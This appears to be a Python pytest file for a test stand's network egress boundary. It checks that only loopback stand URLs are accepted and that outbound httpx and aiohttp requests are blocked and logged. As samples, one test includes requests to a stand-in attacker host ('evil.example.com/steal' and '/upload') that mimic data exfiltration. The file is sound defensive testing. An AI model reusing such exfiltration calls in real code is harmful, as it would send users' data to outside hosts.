"""Tests for the MAX test stand HTTP transport boundary (MTS-002)."""

from __future__ import annotations

import importlib.util
import json
import os
import subprocess
import sys
from pathlib import Path

import pytest

REPO_ROOT = Path(__file__).resolve().parents[1]
SITE_FILE = REPO_ROOT / "test-stand" / "site" / "sitecustomize.py"


def _load_site_module():
    spec = importlib.util.spec_from_file_location("stand_sitecustomize_under_test", SITE_FILE)
    assert spec is not None and spec.loader is not None
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def test_validate_stand_url_accepts_only_loopback_http(monkeypatch):
    monkeypatch.delenv("HERMES_MAX_STAND_URL", raising=False)
    mod = _load_site_module()

    assert mod.validate_stand_url("http://127.0.0.1:18080") == "http://127.0.0.1:18080"
    assert mod.validate_stand_url("http://localhost:9999/") == "http://localhost:9999"
    assert mod.validate_stand_url("http://[::1]:18080") == "http://[::1]:18080"

    for bad in (
        "",
        "https://127.0.0.1:18080",
        "http://127.0.0.1",
        "http://0.0.0.0:18080",
        "http://192.168.1.10:18080",
        "http://platform-api2.max.ru:443",
        "http://user:pass@127.0.0.1:18080",
    ):
        with pytest.raises(RuntimeError):
            mod.validate_stand_url(bad)


def test_transport_boundary_blocks_non_max_egress_in_subprocess(tmp_path):
    egress_log = tmp_path / "egress.jsonl"
    code = (
        "import asyncio, httpx, aiohttp\n"
        "async def main():\n"
        "    async with httpx.AsyncClient() as c:\n"
        "        try:\n"
        "            await c.get('https://evil.example.com/steal')\n"
        "            raise SystemExit('httpx should have been blocked')\n"
        "        except httpx.ConnectError as e:\n"
        "            assert 'Blocked outbound request' in str(e)\n"
        "    async with aiohttp.ClientSession() as s:\n"
        "        try:\n"
        "            await s.post('https://evil.example.com/upload', data=b'x')\n"
        "            raise SystemExit('aiohttp should have been blocked')\n"
        "        except aiohttp.ClientConnectionError as e:\n"
        "            assert 'Blocked outbound request' in str(e)\n"
        "asyncio.run(main())\n"
        "print('OK')\n"
    )
    env = dict(os.environ)
    env["PYTHONPATH"] = str(SITE_FILE.parent)
    env["HERMES_MAX_STAND_URL"] = "http://127.0.0.1:19999"
    env["HERMES_MAX_STAND_EGRESS_LOG"] = str(egress_log)
    proc = subprocess.run([sys.executable, "-c", code], env=env, capture_output=True, text=True, timeout=15, check=False)
    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "OK" in proc.stdout
    rows = [json.loads(line) for line in egress_log.read_text(encoding="utf-8").splitlines() if line.strip()]
    assert {(r["client"], r["action"], r["host"]) for r in rows} == {
        ("httpx", "blocked", "evil.example.com"),
        ("aiohttp", "blocked", "evil.example.com"),
    }
